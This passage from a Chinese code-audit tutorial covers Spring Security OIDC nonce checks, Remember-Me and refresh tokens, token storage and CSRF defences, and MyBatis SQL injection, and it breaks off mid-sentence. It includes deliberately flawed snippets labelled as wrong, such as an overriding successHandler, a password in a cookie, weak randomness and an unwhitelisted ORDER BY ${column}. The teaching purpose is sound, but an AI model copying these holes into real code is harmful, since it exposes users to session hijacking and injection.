iss：token签发者（issuer）
aud：token 的目标客户端（这个例子中就是A网站，不能拿着签发给A网站的token去登录B网站）
exp：过期时间
iat：签发时间
nonce：用于防止重放攻击
```

那么其实关于id_token，其实和JWT的验证流程就比较相似了。

- 验签：校验 id_token 的签名是否合法，确认内容没有被篡改
- 校验 iat、exp 等时间字段，确认 token 未过期、未失效
- 校验 iss（issuer），确认 token 确实来自预期的身份提供方
- 校验 aud（audience），确认这个 token 的目标客户端确实是自己
- 校验 nonce，防止登录流程中的重放攻击
- 在上述校验全部通过后，客户端才会信任其中的 sub（subject，用户唯一身份标识），并将其视为“当前登录用户”的身份依据

从代码审计的角度看来，这一步需要注意和JWT需要注意的东西，不能够漏掉，具体参见3.3.1 JWT 的部分

那`nonce`究竟是什么呢？这个部分是需要客户端来处理，具体而言：

- 客户端需要生成一个高熵的`nonce`参数，随着认证请求发送
- 认证服务提供方，如果收到有`nonce`，则需要在后续发回的`id_token`里面附带上`nonce`。
- 客户端检验`nonce`，需要和自己发出的`nonce`进行对比，看是否匹配。检验通过之后，还需要立即删除或者比较已使用（防止被重放）

下面给出一段在spring security之中的写法
```java
@Configuration
@EnableWebSecurity
public class SecurityConfig {

    @Bean
    public SecurityFilterChain securityFilterChain(HttpSecurity http) throws Exception {
        http
            .authorizeHttpRequests(auth -> auth
                .requestMatchers("/login**", "/oauth2/**", "/error").permitAll()
                .anyRequest().authenticated()
            )
            .oauth2Login(oauth2 -> oauth2
                .loginPage("/login")                    // 自定义登录页面
                .defaultSuccessUrl("/home", true)       // 认证成功默认跳转
                // 注意：这里完全不设置 .successHandler()
                // 也不设置 .userInfoEndpoint() 的自定义服务
            )
            .oauth2ResourceServer(oauth2 -> oauth2
                .jwt(jwt -> jwt.jwtAuthenticationConverter(jwtAuthenticationConverter()))
            )
            .csrf(csrf -> csrf.disable())               // 根据实际场景评估
            .sessionManagement(session -> session
                .sessionCreationPolicy(SessionCreationPolicy.IF_REQUIRED)
            );

        return http.build();
    }
}
```
好消息是，Spring Security 会完整保留默认处理链（包括 nonce 校验、UserService 加载、SavedRequest 处理等）。这是否意味着这个地方不需要额外的安全审计了？

坏消息是，那是使用最基础的默认情况的用例。通常情况下，因为业务逻辑的不同，是需要进行一定的自定义的（尤其是.successHandler()），于是会出现覆盖掉框架逻辑的情况，而这个时候如果不进行正确地的继承和补充，就会出现，以为安全了，实际不安全的问题。

错误示例
```java
.oauth2Login(oauth2 -> oauth2
    .loginPage("/login")
    .defaultSuccessUrl("/home", true)       // 这行实际被覆盖，无效
    .successHandler((req, res, auth) -> {   // 【核心错误点】
        OidcUser user = (OidcUser) auth.getPrincipal();
        saveUserToDatabase(user);           // 直接业务操作
        res.sendRedirect("/home");          // 直接跳转
    })
    .failureHandler(customFailureHandler())
)
```
在这个例子中，.successHandler 使用 Lambda：完全替换默认处理器，没有继承任何框架实现。后续的安全逻辑就可能会被绕过。

正确的例子
```java
.oauth2Login(oauth2 -> oauth2
    .loginPage("/login")
    .defaultSuccessUrl("/home", true)
    .userInfoEndpoint(userInfo -> userInfo
        .oidcUserService(customOidcUserService())  // 优先在这里扩展
    )
    .successHandler(customOidcSuccessHandler())    // 使用继承方式
    .failureHandler(customFailureHandler())
)

@Component
public class CustomOidcSuccessHandler extends SavedRequestAwareAuthenticationSuccessHandler {

    private final UserService userService;

    public CustomOidcSuccessHandler(UserService userService) {
        this.userService = userService;
        setDefaultTargetUrl("/home");
        setAlwaysUseDefaultTargetUrl(true);
    }

    @Override
    public void onAuthenticationSuccess(HttpServletRequest request,
                                        HttpServletResponse response,
                                        Authentication authentication) 
            throws IOException, ServletException {
        
        // 【关键：必须先调用 super，保留框架全部后置逻辑】
        super.onAuthenticationSuccess(request, response, authentication);
        
        // 再执行自定义业务
        OidcUser oidcUser = (OidcUser) authentication.getPrincipal();
        userService.saveOrUpdateUser(oidcUser);
    }
}

@Bean
public OAuth2UserService<OidcUserRequest, OidcUser> customOidcUserService() {
    OidcUserService delegate = new OidcUserService();
    return userRequest -> {
        OidcUser oidcUser = delegate.loadUser(userRequest);  // 先走默认（含 nonce 校验）
        
        // 安全扩展自定义逻辑
        Set<SimpleGrantedAuthority> authorities = new HashSet<>(oidcUser.getAuthorities());
        authorities.add(new SimpleGrantedAuthority("ROLE_USER"));
        
        return new DefaultOidcUser(authorities, oidcUser.getIdToken(), oidcUser.getUserInfo());
    };
}
```
为什么这样更安全？逻辑是什么？
因为在
```java
.userInfoEndpoint(userInfo -> userInfo
    .oidcUserService(customOidcUserService())  // 优先在这里扩展
)
```
之中的`customOidcUserService()`通常会先调用`delegate.loadUser(userRequest)`（即 Spring Security 默认的 OidcUserService）。这就确保了 nonce 校验（防止重放攻击）、state 参数验证、Token 完整性检查、UserInfo 获取等 OIDC 协议层面的安全机制在自定义逻辑之前就已经完成。
而后面的`.successHandler(customOidcSuccessHandler()) `，`CustomOidcSuccessHandler `继承了`SavedRequestAwareAuthenticationSuccessHandler`的所有能力，包括 SavedRequest 处理、SecurityContext 持久化、默认重定向逻辑等。并通过super调用来完整执行。它会执行认证成功后的标准化处理，确保 nonce/state 等前面已完成的校验真正“落地”，同时处理 Session、安全上下文和跳转等。
这样一前一后，实际上就完整地继承了spring security框架原本默认执行地安全机制。


当然，生产环境之下更加安全的做法可能还要考虑几个问题：
- 虽说正确配置的spring security确实能够自动校验`nonce`，但是通常来说还是需要做显示校验进行加固。原因有二：
    - 1.默认配置的方案，在分布式系统的情况下，可能会出现`nonce`对不上的问题，导致这个机制实际上是失效的。尤其无 session 亲和性或使用 Redis 共享存储时。
    - 2.日志和后台监控上，有些时候是需要记录一下校验情况的，当然不要把校验过程中的敏感信息打印到log
- SuccessHandler 中的业务逻辑放置：自定义 CustomOidcSuccessHandler 中，业务操作必须放在 super.onAuthenticationSuccess() 之后。
    - super 调用会完成框架的 SavedRequest 处理、SecurityContext 持久化、重定向等收尾工作。
    - 如果把保存用户到 DB 等敏感/耗时操作放在 super 之前，一旦业务抛出异常，框架清理流程可能未执行，导致状态不一致或安全上下文丢失。
    - 推荐顺序：super 先执行 → 再执行业务逻辑 → 必要时捕获异常并做降级处理（不影响用户跳转）。


除此之外，还有：

##### 第二关：application.yaml的配置问题
```yaml
spring:
  security:
    oauth2:
      client:
        registration:
          keycloak:
            client-id: xxx
            client-secret: xxx
            authorization-grant-type: authorization_code
            redirect-uri: "{baseUrl}/login/oauth2/code/keycloak"
            scope: profile, email   # 误用：缺少 openid
            # redirect-uri 可能写成通配符或未注册
```
比如没有配置openid scope，这种情况下也能够正常跑，但是会降级到普通的OAuth2，导致nonce机制失效，增加重复风险。

##### 第三关：Session与Token存储不当

在无状态或 SPA 场景下仍依赖默认 HttpSession 存储 nonce/token。
```java
// 误用示例（配置 + 代码）
@Bean
public SecurityFilterChain securityFilterChain(HttpSecurity http) throws Exception {
    http
        .sessionManagement(session -> session
            .sessionCreationPolicy(SessionCreationPolicy.STATELESS)  // 误用：无状态却依赖 session nonce
        )
        .oauth2Login(...)  // 默认使用 HttpSession 存储 nonce
        ;
    return http.build();
}

// 另外可能出现的误用：前端直接处理 Token
// 在 Controller 或前端代码中：
@PostMapping("/callback")
public void handleCallback(@RequestBody String idToken) {
    // 直接存 localStorage 或 cookie
    storeInCookie(idToken);  // 高危：扩大重放窗口
}
```

这种情况下：STATELESS 策略下 nonce 无法持久化，导致验证失败或被绕过；Token 明文持久化扩大攻击面。


>PS：题外话，关于架构设计，我们其实可以分析一下，利用OAuth2做第三方认证，这个设计背后的信任假设是什么。
>
>目前大部分平台在注册环节的核心要求，还是需要妥善管理账号——也就是说，不能允许出现大量来源不明的“黑账号”。
>
>那么，为什么很多平台认为通过微信或QQ进行第三方验证注册，可以缓解这一问题呢？其信任基础是什么？
>
>可以理解为，平台默认的假设是：微信和QQ可以妥善管理账号。因此，逻辑链条大致如下：
>
>```
>微信/QQ能够妥善管理注册接口 
>→ 不会出现大量黑微信号/QQ号 
>→ 我的平台基于微信/QQ号进行验证 
>→ 可以避免大量黑账号出现 
>→ 我可以借助微信和QQ现有的安全管理，以较低成本治理账号
>```
>
>听起来这个假设合乎周礼，而且还能节约成本，看起来是一件美事。但这个假设真的可靠吗？
>
>通常情况下，它并不完全可靠。截止目前，微信号和QQ号的买卖甚至可以在淘宝等平台半公开进行。
>
>一个容易理解的类比是：很多平台使用手机号来验证和绑定身份。由于政策和法律原因，手机号的管理相比QQ和微信要严格得多，但仍然存在大规模的手机号交易。这就说明，上述逻辑链条的第二步——“不会出现大量黑号”—就是值得怀疑的。
>
>因此，很多平台的做法是：允许用户通过微信或QQ快速登录，但仍要求绑定手机号——双重验证，看起来安全了些。但题外话是，这依旧不能完全保障安全。
>
>遗憾的是，根据我们对黑产的认知，电话卡号作为身份验证手段，其实已经变得相当脆弱。在校验不严格的情况下，完全可以通过线上接码平台完成短信验证，而且成本非常低廉。因此，很多平台不得不增加更多认证手段，例如一些云服务平台会加入更严格的身份认证、生物信息认证，甚至支付宝认证（显然是阿里体系）等。
>
>当然，在面试时回答问题，可以这样回答，但也不要这样回答。
>
>“安全是一个成本部门”大多数公司如此认为，包括一些很知名的公司也是如此。一些公司no care比如水军号，甚至其他不太合法的账号，甚至为了业务增长，默许纵容这样的账号存在。
>
>这存在一个业务增长和安全平衡的问题。甚至很多时候并不是平衡，而是业务增长远远重要于安全问题。安全问题在很多公司在出事前，只服务于一个主题：合规，不被罚。
>
>因此，可以回答原理和逻辑，但是也要说明和业务之间的平衡和取舍，至少听起来像服务于合规。安全和业务的关系，有些时候就像数学和工程的关系一样。




#### 3.3.6 补充1：Remember-Me

RememberMe是什么？举个例子来说，小明同学登录了A网站，在登录时选择了“记住我”，于是后续一个月的时间里，小明同学访问A网站就不需要登录了。

🤔 嗯，这怎么听起来和JWT或者sessionID很像？

其实本质上目的和作用是不一样的，JWT服务于一种场景，我们想象一个网站，小明需要登录才能够访问home页面和settings页面。

小明同学做了一次登录访问了home页面之后，又想要访问settings页面。如果这个时候系统没有什么机制来记录小明同学的登录状态，那么小明同学就需要再次输入密码进行登录。紧接着小明同学还想访问blog页面，article页面,commments页面……每访问一个页面都需要做一次登录。小明同学抓狂了。

而像JWT和sessionID就是服务于类似的场景的，它们告诉小明同学，你不需要输入密码了，（无感）验证我们就行了。就像给小明贴了一个有时限的，临时的门禁卡，小明走到门禁的地方就会自动验证一下（拦截器），而小明本人只需要走过去，什么都不用做了。

但是这张门禁卡为了安全考虑，是有失效时间的，通常还不能太长（几十分钟到几个小时，时间过长会增大重放风险）。但是小明同学还是不太满意，他想这个小区是我家啊，我天天回家我还需要天天输入密码登记吗？

于是他勾选了一个“记住我”，系统给他发了一个`Remember-Me token`，每次他过门禁的时候，系统先检测他的门禁卡（比如JWT,sessionID）,如果还有效直接放行，如果失效了，就看有没有`Remember-Me token`，如果有，就认为他是小区的合法业主，（无感地）给他换一个新的门禁卡（一个新的JWT,sessionID等）。

这更像是一种机制。

Remember-Me的常规实现。

在传统web应用中通常是
```
sessionID + remember-me cookie
```
像前后端分离的应用
```
access token + refresh token
```

这里先给出一段spring security之中的例子
```java
@Configuration
@EnableWebSecurity
public class SecurityConfig {

    @Bean
    SecurityFilterChain securityFilterChain(
            HttpSecurity http,
            PersistentTokenRepository tokenRepository,
            UserDetailsService userDetailsService
    ) throws Exception {

        http
            .authorizeHttpRequests(auth -> auth
                .requestMatchers("/login", "/css/**", "/js/**").permitAll()
                .anyRequest().authenticated()
            )
            .formLogin(form -> form
                .loginPage("/login")
                .permitAll()
            )
            .rememberMe(remember -> remember
                .rememberMeParameter("remember-me")
                .rememberMeCookieName("remember-me")
                .tokenRepository(tokenRepository)
                .userDetailsService(userDetailsService)
                .tokenValiditySeconds(60 * 60 * 24 * 30)
                .key("a-very-long-random-secret-from-env")
            )
            .logout(logout -> logout
                .deleteCookies("JSESSIONID", "remember-me")
                .permitAll()
            );

        return http.build();
    }

    @Bean
    PersistentTokenRepository persistentTokenRepository(DataSource dataSource) {
        JdbcTokenRepositoryImpl repository = new JdbcTokenRepositoryImpl();
        repository.setDataSource(dataSource);
        return repository;
    }
}
```
配套的表单
```sql
create table persistent_logins (
    username varchar(64) not null,
    series varchar(64) primary key,
    token varchar(64) not null,
    last_used timestamp not null
);
```

我们观察这个代码，一些基础的问题很显然
1. 有没有硬编码key,有没有用很简单的key：`.key("a-very-long-random-secret-from-env")`
2. 看application.yaml之中的配置，有没有针对cookie的csrf安全防护，比如samesite,httponly,Secure,Path,Max-Age / Expires,Domain
3. token常见的有效期问题，虽说要rememberMe，但是通常没有必要rememberMe一年，对吧？普通的系统，一般是7天，14天，30天。
```java
//危险的配置
.tokenValiditySeconds(Integer.MAX_VALUE)
.tokenValiditySeconds(60 * 60 * 24 * 365)
.tokenValiditySeconds(-1)
```
4. token常见的注销问题，如果rememberMe在用户选择注销登录时，没有同步注销/清理，下次访问依旧会免登录。一些开发者可能会记得注销JWT/sessionID，但是可能会忘记rememberMe。当然，也不排除都忘记了的可能。
```java
            .logout(logout -> logout
                .deleteCookies("JSESSIONID", "remember-me")
                .permitAll()
```
5. 是否使用了简单 Hash-Based Remember-Me，通常推荐的是persistent token remember-me。像这种简单Hash-Based rememberMe最大的问题就是，服务端不会保存token状态。因此只会判定是否过期了，无法主动拉黑或者注销某个token。在这种情况下，如果一个token泄露了，在这个token失效前，我们大概率对它无计可施。
```java
base64(username:expirationTime:algorithmName:signature)

.rememberMe(remember -> remember
    .key("mySecret")
    .tokenValiditySeconds(60 * 60 * 24 * 30)
)
```
6. 像token这个东西，通常也不建议明文保存，一般认为只保存`token hash`这个东西更加合适
```sql
create table persistent_logins (
    username varchar(64) not null,
    series varchar(64) primary key,
    token varchar(64) not null,
    last_used timestamp not null
);
```
7. 自研 Remember-Me 是否把敏感信息放进 Cookie，比如：
```java
Cookie cookie = new Cookie("remember-me", userId + ":" + password);
```
一个误区是，`token`是加密的，放点敏感信息问题也不大。但问题在于，很多`token`算法本身并不是加密的。这个地方需要强调的是rememberMe更像是一种机制，不是一种`token`算法本身。这个`token`究竟是不是加密的，要看开发者究竟用了什么算法。比如像下面这些都算不上是加密的`token`：
```java
Base64.getEncoder()
URLDecoder.Eecode
MD5
DigestUtils.md5DigestAsHex
```
另一点就是，通常不建议信任`token`之中，用户提供的`role`等参数，需要后端再进行查验。

8. 然后是日志不要乱打印`token`这样敏感的参数。


🖊 然后，我们再讨论一些更有趣，更rememberMe本身的场景：

**第一个场景：是否及时吊销了`rememberMe token`**

我们来看这样一个场景。小明同学的A网站账号被小黄同学盗用了，于是，小明同学紧急修改了自己的密码来保护自己的账号。在这个场景下我们需要做点什么。

更新密码，然后吊销之前的`access token`（比如JWT，sessionID）？

这样足够吗？

其实是不够的，我们说过，当系统检测`access token`过期之后，会看有没有`rememberMe token`，如果有的话，就再颁发一个`access token`。小黄同学就可以继续美美地登录了。

更糟糕地是，如果修改密码不需要输入原始密码，小黄同学甚至可以改掉小明同学的密码。

因此，在代码审计的步骤里面，我们要分析这一部分的逻辑：
- 首先，修改代码之前，有没有做验证，比如验证原始密码，或者做邮箱，短信验证等
- 修改了密码后，有没有注销旧得`access token`和`rememberMe token`？
如果使用 Spring Security 默认表：
```sql
delete from persistent_logins where username = ?;
```

延申到其他的场景，比如管理员要暂时封禁一个账户，就不能只拉黑`access_token`，还需要拉黑`rememberMe token`。

总结来说就是：
- 敏感的操作，如修改密码，提现，转账，创建API key等，不能够以`rememberMe`的弱登录为准，要有二次验证
- 需要吊销`access_token`的场景，都需要考虑一下`rememberMe token`是否需要同时吊销了


**第二个场景：随机数是否安全**

为什么随机数很重要？因为作为登录凭证，`rememberMe token`需要不可预测，如果随机数不安全，就会影响到这个不可预测。而攻击者如果通过猜测，遍历得到了某个合法的`token`，很显然就能够用于去登录不属于他的账号。

这个比较危险
```java
Random random = new Random();
UUID.randomUUID(); // 勉强可用但不如 SecureRandom 明确
System.currentTimeMillis();
username + timestamp;
```
建议使用
```java
SecureRandom secureRandom = new SecureRandom();
byte[] bytes = new byte[32];
secureRandom.nextBytes(bytes);
String token = Base64.getUrlEncoder().withoutPadding().encodeToString(bytes);
```
在启用spring security的时候，生成随机`token`的过程，是框架自动进行的，默认使用的是`SecureRandom`。在不启用spring security的情况下需要关注这点。


#### 3.3.7 补充2：SSO（Single Sign-On）


这里仅做一个机制的解释，SSO 是一种让用户一次登录后访问多个系统的机制。

在现代系统里，通常会基于 OIDC 来实现。

多个业务系统作为 RP，统一接入同一个 OP/IdP。用户首次访问某个系统时，会通过 OIDC 流程到 IdP 完成认证。认证成功后，IdP 建立自己的登录会话，同时业务系统建立本地会话。

之后用户再访问其他接入同一 IdP 的系统时，这些系统虽然也会发起 OIDC 登录流程，但由于 IdP 已经识别到用户已有会话，所以无需再次输入密码，从而实现单点登录。SSO 本质上依赖的是多个应用对同一个身份源的信任，以及对该身份源会话的复用。

因此SSO实现的究竟安不安全，首先要看是用什么实现的，比如现在常见的OAuth2 / OIDC，老一点系统常用的SAML，CAS，知道了SSO是用什么实现的之后，然后再去看针对于这个机制实现的是否安全。


#### 3.3.8 补充3：Access Token / Refresh Token

前面在 OAuth 2.0 中其实已经讨论过相关内容，这里主要作为一个补充说明。

我们可以把 **Access Token** 和 **Refresh Token** 理解成“两把用途不同的钥匙”。需要注意的是，这里讨论的是一种**令牌协作机制**，而不是某种具体的 `token` 生成算法。换句话说，`access token` 并不等同于某一种固定实现，它既可以是 `session id`，也可以是 `JWT`，或者其他形式的令牌。

- **Access Token**：可以理解为“工作钥匙”，通常是短期有效的，用来访问受保护的 API。
- **Refresh Token**：可以理解为“续期钥匙”，通常有效期更长，用来换取新的 `access token`。

那么，为什么不直接使用一个长期有效的 `access token`，而是要引入这样一套看起来更复杂的机制呢？

原因在于，`access token` 本身往往拥有较强的访问能力。它更像是“金库的钥匙”：一旦泄露，攻击者就可能直接利用它访问受保护资源。如果它还是一个长期有效的令牌，那么风险就会被进一步放大。相反，将 `access token` 设计为短期有效，可以显著缩小风险窗口。这样即使攻击者窃取到了它，也可能很快失效，或者至少无法在较长时间内持续使用。

但这也引出了另一个关键点：**`refresh token` 实际上往往更加敏感。**  
因为一旦攻击者获取了 `refresh token`，就可能通过它不断申请新的 `access token`，从而持续维持访问能力。

正因为如此，`refresh token` 在安全模型中的定位，和 `remember-me token` 有一定相似之处：它不仅仅是一个“长期凭证”，还需要随着具体业务逻辑，支持诸如以下能力：

- 吊销（revocation）
- 轮换（rotation）
- 风险审计（risk auditing）
- 设备管理（device management）

在实践中，`refresh token` 通常会被存放在 Cookie 中，并结合如下属性进行保护：

- `HttpOnly`
- `Secure`
- `SameSite`

这也意味着，它需要受到与其他存放在该位置的敏感凭证同等级别的保护。换言之，**不要因为它“不直接访问资源”，就低估它的安全重要性**；从某种意义上说，`refresh token` 往往比 `access token` 更值得谨慎对待。

关于代码方面， Spring 生态已经提供了官方 refresh token 方案，但是否需要你自己写，取决于你是在“做授权服务器”，还是只是“做一个普通登录系统”。


比如以下是一段配置
```java
//授权服务器配置
@Configuration
@EnableWebSecurity
public class AuthorizationServerConfig {

    @Bean
    @Order(1)
    public SecurityFilterChain authorizationServerSecurityFilterChain(HttpSecurity http) throws Exception {
        OAuth2AuthorizationServerConfiguration.applyDefaultSecurity(http);
        return http.build();
    }

    @Bean
    @Order(2)
    public SecurityFilterChain defaultSecurityFilterChain(HttpSecurity http) throws Exception {
        http
            .authorizeHttpRequests(authorize -> authorize.anyRequest().authenticated())
            .formLogin(Customizer.withDefaults());

        return http.build();
    }
}
```
```java
@Bean
public RegisteredClientRepository registeredClientRepository() {
    RegisteredClient registeredClient = RegisteredClient.withId(UUID.randomUUID().toString())
            .clientId("demo-client")
            .clientSecret("{noop}demo-secret")
            .clientAuthenticationMethod(ClientAuthenticationMethod.CLIENT_SECRET_BASIC)
            .authorizationGrantType(AuthorizationGrantType.AUTHORIZATION_CODE)
            .authorizationGrantType(AuthorizationGrantType.REFRESH_TOKEN)
            .redirectUri("http://127.0.0.1:8080/login/oauth2/code/demo-client")
            .scope(OidcScopes.OPENID)
            .scope("read")
            .tokenSettings(TokenSettings.builder()
                    .accessTokenTimeToLive(Duration.ofMinutes(15))
                    .refreshTokenTimeToLive(Duration.ofDays(7))
                    .reuseRefreshTokens(false)
                    .build())
            .build();

    return new InMemoryRegisteredClientRepository(registeredClient);
}
```
这里有 3 个点最重要：
1. `authorizationGrantType(AuthorizationGrantType.REFRESH_TOKEN)`,这表示这个客户端允许使用 refresh token grant。
2. `refreshTokenTimeToLive(Duration.ofDays(7))`,这是`refresh token`的有效期配置。这个能力由 `TokenSettings`提供。这个地方很显然不建议时间配置得过长。
3. `reuseRefreshTokens(false)`,设为`false`表示不复用`refresh token`，也就是每次刷新时都会下发新的 `refresh token`；官方 API 说明写得很明确。默认值是`true`。这个地方建议轮换，更容易防范盗用和重放。
比如repository实现下需要这个类似于样子
```java
@Repository
public class AuthorizationQueryRepository {

    private final JdbcTemplate jdbcTemplate;

    public AuthorizationQueryRepository(JdbcTemplate jdbcTemplate) {
        this.jdbcTemplate = jdbcTemplate;
    }

    public List<String> findAuthorizationIdsByPrincipalName(String username) {
        return jdbcTemplate.query(
                "select id from oauth2_authorization where principal_name = ?",
                (rs, rowNum) -> rs.getString("id"),
                username
        );
    }

    public void deleteById(String id) {
        jdbcTemplate.update("delete from oauth2_authorization where id = ?", id);
    }
}
```


#### 3.3.9 补充4：sessionStorage / Cookie /localStorage 区别在哪里？

有这样一个场景，小明同学打开了 A 网站的页面进行浏览，他看中了一个心仪的物品 B，于是需要登录进行购买。小明同学点击登录按钮，完成登录后顺利下单，然后继续保持登录状态浏览 A 网站，并在页面之间不断跳转。一切看起来都很正常。

紧接着，小明同学又看上了物品 C 和 D。为了方便对比，他在原来的 Tab 中打开了 C，又新开了一个 Tab 打开 D 进行比较。比对之后，小明决定购买 D。

结果，当他准备付款时，却发现自己竟然没有登录，需要重新登录一次！

恼羞成怒的小明索性关闭了整个浏览器，再重新打开 A 网站。结果这一次，他彻底退出了登录，需要重新登录。

为什么会这样？

原因就在于：网站的“登录状态”通常会被保存在浏览器中的某个存储区域，而不同存储方式的生命周期和作用范围并不一样。

通常来说，登录状态可能被保存在下面三种地方：

- Cookies：浏览器会自动在请求中携带
- localStorage：浏览器提供的持久化本地存储
- sessionStorage：浏览器提供的会话级本地存储（仅当前 Tab 有效），有时会被塞在前端隐藏的表单里（过时的方案）

另外，这里要区分一下 sessionStorage 和 Session Cookie：
- Session Cookie依旧是放在Cookie里面的，只是这个Cookie通常策略是不持久化存储，关闭浏览器就会失效。
- sessionStorage存放地点，需要看情况，有浏览器保持的，有前端保持的，关闭Tab就会失效。

那么小明同学遇到的这种情况，其实就是sessionStorage的存储方式，登录状态只在当前tab下有效。

这种用法说新不新，说旧不旧。主要是在有一段时间里，对一些旧系统进行改造，比如做前后端分离时，一定程度上为了兼容，为了工程效率采用的方案。后面并没有广泛被使用的原因很显然，不是很合适目前微服务的框架 ，不是很方便，toC情况下用户会很烦。当然也不是完全没有应用场景的，比如一些安全要求严格的场景，如果确实希望仅在单个tab下保持登录状态，关闭就要重新登陆，也不是不可以。

当然除了很不好用，我们其实更加关注的是安不安全。

| 特性       | Cookie           | localStorage | sessionStorage |
| -------- | ---------------- | ------------ | -------------- |
| 自动随请求发送  | √                | ×            | ×              |
| 服务端可读    | √                | ×            | ×              |
| 前端 JS 可读 | 部分可（HttpOnly 不可） | √            | √              |
| 多 Tab 共享 | √                | √            | ×              |
| 浏览器关闭后保留 | 可配置              | √            | ×              |
| 适合登录态    | √ 最常见            | ⚠️ 有风险       | × 不适合          |
| 

由此我们可以去理解，有些时候不是说某种token算法带来的风险（由算法带来的，很多时候是密码学层面的问题），而是：
- 这个 Token 被存放在什么地方
- 浏览器会如何处理它
- 它会以什么机制参与请求

也就是说：“Token 的安全性” 很大程度上取决于 “存储介质的行为”。

如果把JWT放在Cookie里面，那么JWT就是Cookie，会被浏览器自动携带着，就会有CSRF风险。
```http
Set-Cookie: token=jwt_xxx
```

把SessionID放在localStorage，那么浏览器就不会自动携带它，它某种意义上就不算是“Cookies”，CSRF风险减小了。
```javaScript
localStorage.setItem("token", jwt)
```
但是对应的，既然你不让浏览器自己带，那你只能够自己携带，自己携带的话，那得用JS操作吧？
```javaScript
fetch(url, {
  headers: {
    Authorization: `Bearer ${token}`
  }
})
```
能够用JS读，是不是就至少给了有XSS的可能？


因此在安全审计时，我们真正需要理解的是：
- 开发者想实现的认证模型是什么
- 他们以为自己在用什么
- 实际上浏览器又会如何处理

比较恐怖的场景是，开发者不知道自己想要的是哪种安全机制，实现了一个原理他们不够清楚的安全机制，然后不知道浏览器后面会做什么……理论上来说，在有严格开发规范的公司里，这样的事情出现概率低。值得担忧的是小企业，或者小项目外包的场景。

比如一些糟糕的情景：
- 明明用的是JWT，想用的也是JWT，结果塞到Cookie里面去了，然后又没有做对应的CSRF防护措施，以为JWT本身是防CSRF的。
- 或者，为防CSRF，把cookie/sessionID放到了localStorage里面去，同时认为cookie/sessionID不需要防护XSS。于是攻击者直接`localStorage.getItem("token")`



基于这个，我们再来分析几个现代主流的做法。

第一个是一个早一点的做法，也就是我们常说的`csrf token`，现在很多面经里面依旧还是采用的一种说法。

比如在cookie场景之下，在前端页面塞一个`csrf token`在隐藏的表单里面，后面发送请求时通过前端页面来携带这个`csrf token`。例如：
```html
<input type="hidden" name="csrf_token" value="xxxx">
```
在典型 CSRF 场景下，攻击者虽然能诱导用户发请求，但无法读取受害网站的页面内容。也就是说：攻击者可以“让浏览器发请求”，但无法知道真正的`csrf token`是什么。因此即使浏览器自动带上了认证 Cookie,攻击者也没法同时伪造`csrf_token`。


不过：“把 CSRF Token 塞进页面里” 本身也不是唯一方案。
后来逐渐流行起另一种更现代的做法：Double Submit Cookie（双重提交 Cookie）

它的核心思路是：
- 一个 Cookie 用于认证（通常是 HttpOnly）
- 另一个 Cookie 用于保存 CSRF Token（通常不给 HttpOnly）
例如：
```http
Set-Cookie: sessionid=xxx; HttpOnly
Set-Cookie: csrf_token=abcd
```
这个地方，`sessionid`，用于认证， JS 不可读（httponly），浏览器自动携带；`csrf_token`，不设置 HttpOnly，JS 可以读取，浏览器同样会自动携带


发送请求时，浏览器会自动带上：
```http
Cookie: sessionid=xxx; csrf_token=abcd
```
与此同时,前端 JS 再主动读取：
```http
document.cookie
```
把`csrf_token`再放到：
```http
X-CSRF-Token: abcd
```
或者：
```http
csrf_token=abcd
```
服务器收到后，对两个`csrf_token`是否一致进行比对。

这个方案之所以成立在于，在传统的CSRF场景之下，攻击者是无法知道cookie的具体值的，只是利用了浏览器自带的动作。因此在这里也无法伪造由前端 JS 自带的那个`csrf cookies`

PS:补充一点是，很显然这两个方案都有 JS 的操作框架，不会天然地防XSS。


结合起来，我们总结一下，现代完整的登录框架实践比如有
- JWT + HttpOnly Cookie：即把JWT放入Cookie中，同时配置CSRF防护，比如HttpOnly，SameSite，CSRF Token（比如上面所说的两种携带方案），Origin 校验等
- Session + HttpOnly Cookie，同时也要配合上述的防护。

PS：其实不怎么喜欢放在localstorage里面，因为XSS风险更大。而XSS的危害是要大于CSRF的。我们在做代码审计的时候也可以关注，JWT放在cookie里面不一定是错的，注意看有没有对应的防护措施。



### 3.4 数据库与数据安全（DAO层 / Mapper / Repository）

谈到数据库，值得令我们关注的，就是数据库注入问题。我们暂且以三种案例进行讨论：

**（1）MyBatis**

在使用 MyBatis 时，从审计角度来看，应重点关注参数绑定方式：

- `#{}`：表示预编译参数绑定（PreparedStatement），**安全**
- `${}`：表示字符串拼接，**存在 SQL 注入风险**

✅ 正确使用方式：
```java
@Select("SELECT * FROM address_book WHERE id = #{id}")
````

❌ 错误使用方式：
```java
@Select("SELECT * FROM address_book ORDER BY ${column}")
```
`${}` 会将参数直接拼接进 SQL，如果参数来源于用户输入，则可能导致 SQL 注入。

一般情况下，项目中应尽量避免使用 `${}`。但需要注意的是，在 `ORDER BY` 场景中：

- 字段名无法使用 `#{}` 绑定
- **只能使用 `${}` 进行拼接**

因此，这种场景应该尤为关注：
- `${}` 的参数是否来源于用户输入
- 是否对字段值做了限制（如白名单）
- 是否存在直接透传参数的情况

安全的使用是（白名单限制）：

```java
public String getOrderByColumn(String column) {
    List<String> whitelist = Arrays.asList("id", "name", "create_time");
    if (whitelist.contains(column)) {
        return column;
    }
    return "id";
}
```

```java
@Select("SELECT * FROM address_book ORDER BY ${column}")
List<AddressBook> list(@Param("column") String column);
```

```java
String safeColumn = getOrderByColumn(userInput);
mapper.list(safeColumn);
```

PS：补充一个后来发现的问题。后来我观察 C# 相关的 SQL 处理时发现，其实也存在同样的问题。

C# 一个很好用的点在于，它的查询通常会比较“自动化”地去做参数化处理。但在 `order by` 场景下，这种机制其实依旧无能为力。

一种常见的解释是：我们无法对 `order by` 后面的参数进行参数化。这个说法没错，但还不算本质。

更本质的原因在于：`order by` 后面的内容，本质上是“列名”。而列名、表名这类结构性标识符，和 `id`、字符串等普通参数不一样，它们本身无法像普通值那样参与预编译（本质上是：SQL 的结构部分无法被参数化绑定）。

好消息是，这类列名通常不太需要用户直接输入，因此真正暴露在用户可控输入中的概率并不算高。

坏消息是，这意味着，这种情况并不只存在于 `order by`。  
`order by` 只是一个非常经典、也最容易被注意到的场景，它实际上说明了一件更糟糕的事情：

> 只要某个 SQL 位置需要“列名”或“表名”这类结构性内容，就可能天然无法参数化绑定。

也就是说，这种“无法预编译”的危险场景，很可能不仅存在于 `order by`，还可能出现在其他需要动态列名、动态表名的地方。

因此，一方面，开发者在编写代码时，如果直接尝试使用 `#{}`（至少在 C# 里）通常会直接报错；  
另一方面，当代码中出现 `${列名}` 这种写法时，就必须额外关注：

- 这个列名是否来自用户输入？
